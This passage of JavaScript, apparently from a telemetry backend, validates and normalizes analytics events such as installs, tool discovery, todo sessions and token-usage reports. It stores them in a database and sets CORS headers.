  }
  if (!outcomes.has(body.outcome)) {
    return "Invalid install outcome";
  }
  if (!sources.has(body.source)) {
    return "Invalid install source";
  }
  if (body.install_method != null && !methods.has(body.install_method)) {
    return "Invalid install_method";
  }
  if (body.placement != null && !placements.has(body.placement)) {
    return "Invalid install placement";
  }
  if (body.failure_stage != null && !/^[a-z0-9_]{0,64}$/i.test(body.failure_stage)) {
    return "Invalid failure_stage";
  }
  if (body.outcome !== "failure") {
    body.failure_stage = null;
  }
  body.conversion_id = body.conversion_id.toLowerCase();
  body.id = body.id || body.conversion_id;
  body.event_id = body.event_id || crypto.randomUUID();
  for (const field of ["stage", "outcome", "source", "placement", "install_method", "failure_stage"]) {
    if (body[field] != null) body[field] = String(body[field]).slice(0, 100);
  }
  return null;
}

// Normalize a token-subscription event in place. account_id is required for
// all of them; account_linked is the analytics<->account join event and also
// requires the telemetry id. Returns an error string or null.
function normalizeSubscriptionEvent(body) {
  if (typeof body.account_id !== "string" || body.account_id.length === 0) {
    return "Missing account_id";
  }
  body.account_id = body.account_id.slice(0, 96);
  for (const field of ["tier", "model"]) {
    if (body[field] != null) {
      body[field] = String(body[field]).slice(0, 200);
    }
  }
  return null;
}

function normalizeDiscoveryEvent(body) {
  const phases = new Set(["browse", "details", "select", "suggest", "unknown"]);
  const outcomes = new Set(["success", "failure"]);
  const failures = new Set([
    "disabled", "invalid_input", "invalid_category", "timeout",
    "connect_error", "transport_error", "http_error", "body_error",
    "response_too_large", "invalid_json", "invalid_response",
  ]);
  if (typeof body.request_id !== "string" || body.request_id.length === 0) {
    return "Missing request_id";
  }
  if (!/^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/i.test(body.request_id)) {
    return "Invalid request_id";
  }
  if (!phases.has(body.phase)) {
    return "Invalid discovery phase";
  }
  if (!outcomes.has(body.outcome)) {
    return "Invalid discovery outcome";
  }
  if (body.outcome === "failure" && !failures.has(body.failure_reason)) {
    return "Invalid discovery failure_reason";
  }
  if (body.outcome === "success") {
    body.failure_reason = null;
  }
  body.request_id = body.request_id.slice(0, 96);
  for (const field of ["category", "selected_tool"]) {
    if (body[field] != null) {
      body[field] = String(body[field]).slice(0, 100);
      if (!/^[a-z0-9][a-z0-9 ._+\/-]{0,99}$/i.test(body[field])) {
        return `Invalid discovery ${field}`;
      }
    }
  }
  body.http_status = body.http_status == null ? null : Math.max(100, Math.min(599, Number(body.http_status) || 0));
  body.latency_ms = Math.max(0, Math.min(300_000, Number(body.latency_ms) || 0));
  body.response_bytes = body.response_bytes == null ? null : Math.max(0, Math.min(1_048_576, Number(body.response_bytes) || 0));
  body.result_count = body.result_count == null ? null : Math.max(0, Math.min(10_000, Number(body.result_count) || 0));
  body.benchmark_run = body.benchmark_run === true;
  return null;
}

function normalizeTodoSessionEvent(body) {
  const uuidV4 = /^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/i;
  const endReasons = new Set([
    "normal_exit", "panic", "signal", "disconnect", "reload", "superseded", "unknown",
  ]);
  if (typeof body.correlation_id !== "string" || !uuidV4.test(body.correlation_id)) {
    return "Invalid todo correlation_id";
  }
  // This event must never carry the persistent telemetry ID. Its required `id`
  // envelope field is the same ephemeral UUID used for the within-session join.
  if (body.id !== body.correlation_id) {
    return "Todo id must equal correlation_id";
  }
  if (!endReasons.has(body.session_end_reason)) {
    return "Invalid todo session_end_reason";
  }

  for (const field of [
    "todos_created", "todos_completed", "todos_abandoned", "todo_updates",
    "groups_completed", "groups_total", "max_todo_list_size", "confidence_count",
    "completion_confidence_count", "understands_user_intent_count",
    "closed_feedback_loop_count", "end_to_end_ownership_count",
  ]) {
    body[field] = Math.max(0, Math.min(1_000_000, Math.trunc(Number(body[field]) || 0)));
  }
  for (const field of [
    "confidence_min", "confidence_mean", "completion_confidence_min",
    "completion_confidence_mean", "understands_user_intent_min",
    "understands_user_intent_mean", "closed_feedback_loop_min",
    "closed_feedback_loop_mean", "end_to_end_ownership_min", "end_to_end_ownership_mean",
  ]) {
    body[field] = body[field] == null
      ? null
      : Math.max(0, Math.min(100, Number(body[field]) || 0));
  }
  return null;
}

async function insertDynamic(env, table, entries) {
  const columns = entries.map(([name]) => name);
  const placeholders = columns.map(() => "?").join(", ");
  const sql = `INSERT OR IGNORE INTO ${table} (${columns.join(", ")}) VALUES (${placeholders})`;
  const values = entries.map(([, value]) => value);
  const result = await env.DB.prepare(sql).bind(...values).run();
  if (env.DB_MAIN) {
    lastObservedBulkDbSizeBytes = result?.meta?.size_after || lastObservedBulkDbSizeBytes;
  } else {
    observeDbSize(result);
  }
  return result;
}

function boolToInt(value) {
  return value ? 1 : 0;
}

const USAGE_REPORT_SOURCES = new Set(["agent", "compaction", "sidecar"]);
const USAGE_TOKEN_FIELDS = [
  "input_tokens",
  "output_tokens",
  "cache_read_input_tokens",
  "cache_creation_input_tokens",
  "total_tokens",
];
// One provider response cannot plausibly exceed this; rejects garbage that
// would otherwise poison the spend rollup.
const MAX_USAGE_TOKENS_PER_REPORT = 50_000_000;

function normalizeUsageLabel(value) {
  if (typeof value !== "string") {
    return "";
  }
  return value.trim().slice(0, 120);
}

// Validates legacy native buckets separately from canonical disjoint v2.
// Dedicated FIREHOSE_USAGE preserves all buckets and the contract version.
export function normalizeUsageReportEvent(body) {
  if (typeof body.id !== "string" || !body.id.trim() || new TextEncoder().encode(body.id).length > 96) return "Invalid usage_report id";
  for (const field of ["provider", "model", "build_channel"]) {
    if (body[field] != null && (typeof body[field] !== "string" || body[field].trim().length > 120)) return `Invalid usage_report ${field}`;
  }
  body.usage_contract_version ??= 1;
  if (![1, 2].includes(body.usage_contract_version)) return "Invalid usage_report usage_contract_version";
  if (body.usage_contract_version === 2 && body.occurred_at == null) return "Missing usage_report occurred_at";
  if (typeof body.event_id !== "string" || !body.event_id.trim() || body.event_id.length > 120) return "Invalid usage_report event_id";
  if (body.is_ci != null && typeof body.is_ci !== "boolean") return "Invalid usage_report is_ci";
  body.is_ci ??= false;
  body.build_channel = normalizeUsageLabel(body.build_channel);
  if (body.occurred_at != null) {
    const value = body.occurred_at;
    const timestamp = typeof value === "string" && /^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}(?:\.\d{1,3})?Z$/.test(value) ? Date.parse(value) : NaN;
    if (!Number.isFinite(timestamp) || new Date(timestamp).toISOString().slice(0, 10) !== value.slice(0, 10)
      || timestamp < Date.now() - 7 * 86400000 || timestamp > Date.now() + 300000) {
      return "Invalid or expired usage_report occurred_at";
    }
    body.occurred_at = new Date(timestamp).toISOString();
  }
  if (!USAGE_REPORT_SOURCES.has(body.source)) {
    return "Invalid usage_report source";
  }
  body.provider = normalizeUsageLabel(body.provider);
  body.model = normalizeUsageLabel(body.model);
  if (!body.model) {
    return "Missing usage_report model";
  }
  const suppliedTotal = body.total_tokens;
  for (const field of USAGE_TOKEN_FIELDS) {
    const value = body[field] ?? 0;
    if (!Number.isInteger(value) || value < 0 || value > MAX_USAGE_TOKENS_PER_REPORT) {
      return `Invalid usage_report ${field}`;
    }
    body[field] = value;
  }
  if (body.usage_contract_version === 2) {
    const total = body.input_tokens + body.output_tokens + body.cache_read_input_tokens + body.cache_creation_input_tokens;
    if (total > MAX_USAGE_TOKENS_PER_REPORT || (suppliedTotal != null && suppliedTotal !== total)) return "Invalid usage_report total_tokens";
    body.total_tokens = total;
  }
  const responses = body.responses ?? 1;
  if (!Number.isInteger(responses) || responses < 1 || responses > 10_000) {
    return "Invalid usage_report responses";
  }
  body.responses = responses;
  body.provider_end = body.provider;
  body.model_end = body.model;
  body.step = body.source;
  return null;
}

async function recordDailyModelUsage(env, body) {
  const digest = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(JSON.stringify([body.id, body.event_id])));
  const receiptKey = digest;
  const usageDate = (body.occurred_at || new Date().toISOString()).slice(0, 10);
  await env.DB.prepare(`
    INSERT INTO usage_report_ledger (
      usage_date, source, provider, model, build_channel, is_ci, responses,
      input_tokens, output_tokens, cache_read_input_tokens,
      cache_creation_input_tokens, total_tokens, receipt_key, usage_contract_version
    ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
    ON CONFLICT(receipt_key) DO NOTHING
  `).bind(
    usageDate,
    body.source,
    body.provider || "",
    body.model,
    body.build_channel || "",
    boolToInt(body.is_ci),
    body.responses,
    body.input_tokens,
    body.output_tokens,
    body.cache_read_input_tokens,
    body.cache_creation_input_tokens,
    body.total_tokens,
    receiptKey,
    body.usage_contract_version,
  ).run();
}

function jsonResponse(data, status = 200, cors = null) {
  return new Response(JSON.stringify(data), {
    status,
    headers: {
      "Content-Type": "application/json",
      ...(cors || corsHeaders()),
    },
  });
}

function corsHeaders(request = null, env = null) {
  // Default policy: ALLOWED_ORIGIN var (currently "*"; telemetry is anonymous
  // and unauthenticated). Website beacon origins are additionally echoed back
  // explicitly, so browser preflights keep passing even if ALLOWED_ORIGIN is
  // ever narrowed away from "*".
  let allowOrigin = env?.ALLOWED_ORIGIN || "*";
  const origin = request?.headers?.get?.("Origin");
  const headers = {
    "Access-Control-Allow-Methods": "POST, OPTIONS",
    "Access-Control-Allow-Headers": "Content-Type",
  };
  if (origin && WEB_ALLOWED_ORIGINS.has(origin)) {
    allowOrigin = origin;
    headers["Vary"] = "Origin";
  }
  headers["Access-Control-Allow-Origin"] = allowOrigin;
  return headers;
}
